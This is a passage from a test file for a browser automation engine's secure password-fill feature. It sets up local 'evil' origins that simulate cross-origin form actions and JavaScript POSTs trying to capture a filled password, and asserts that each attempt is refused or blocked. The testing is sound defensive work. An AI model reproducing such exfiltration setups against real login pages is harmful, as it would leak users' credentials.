        engine.call("browser_press", { tabId, key: "Backspace" }),
        /securely filled/i,
      );
      await assert.rejects(
        engine.call("browser_type", { tabId, text: "leak" }),
        /securely filled/i,
      );
      await assert.rejects(
        engine.call("browser_type", { tabId, selector: "#if-pw", text: "leak" }),
        /securely filled/i,
      );
      const iframeTabKey = await engine.call("browser_press", { tabId, key: "Tab" });
      assert.equal(iframeTabKey.pressed, "Tab");

      // 6. Cross-origin <form action> MUST be refused BEFORE writing any secret!
      await engine.call("browser_navigate", { tabId, url: `${appOrigin}/evil-action` });
      await assert.rejects(
        engine.secureFill({
          tabId,
          origin: appOrigin,
          allowLocalHttp: true,
          fields: [{ key: "password", name: "password", kind: "password", value: secretPw }],
          submit: true,
        }),
        (err) => err.secureCode === "cross_site_action",
      );
      const pwAfterRefusal = await engine.call("browser_eval", { tabId, expression: "document.getElementById('pw').value" });
      assert.equal(pwAfterRefusal.value, "", "Pre-fill refusal must never write the secret to the DOM");
      assert.equal(evilPosts.length, 0);

      // 7. Cross-origin JS POST during formless submit is blocked at CDP network boundary while CDN GET succeeds, and post-login redirect succeeds after disarm!
      await engine.call("browser_navigate", { tabId, url: `${appOrigin}/evil-js-post` });
      await assert.rejects(
        engine.secureFill({
          tabId,
          origin: appOrigin,
          allowLocalHttp: true,
          fields: [{ key: "password", name: "password", kind: "password", value: secretPw }],
          submit: { selector: "#sub" },
        }),
        (err) => err.secureCode === "cross_site_submit",
      );
      await new Promise((r) => setTimeout(r, 250));
      assert.equal(evilPosts.length, 0, "Cross-origin POST during submit window must be blocked by CDP Fetch guard");
      assert.ok(cdnHits.length >= 1, "Passive CDN Script GET must be allowed during submit window");
      assert.ok(engine.getSecretLock(tabId), 'a failed submit must still protect populated fields');

      await engine.call('browser_navigate', { tabId, url: `${appOrigin}/evil-js-post?clear` });
      await assert.rejects(engine.secureFill({
        tabId, origin: appOrigin, allowLocalHttp: true,
        fields: [{ key: 'password', name: 'password', kind: 'password', value: secretPw }],
        submit: { selector: '#sub' },
      }), err => err.secureCode === 'cross_site_submit');
      assert.equal(engine.getSecretLock(tabId), null, 'cleared fields must not leave a stale lock');

      // Post-login redirect to cross-origin SSO/2FA after submit window succeeds without ERR_BLOCKED_BY_CLIENT
      await engine.call("browser_navigate", { tabId, url: `${evilOrigin}/sso-2fa` });
      const ssoSnap = await engine.call("browser_snapshot", { tabId });
      assert.match(ssoSnap.text, /2FA Check Passed/);
    } finally {
      await engine.close();
      await new Promise((r) => appServer.close(r));
      await new Promise((r) => evilServer.close(r));
      await rm(filesDir, { recursive: true, force: true });
    }
  });
});
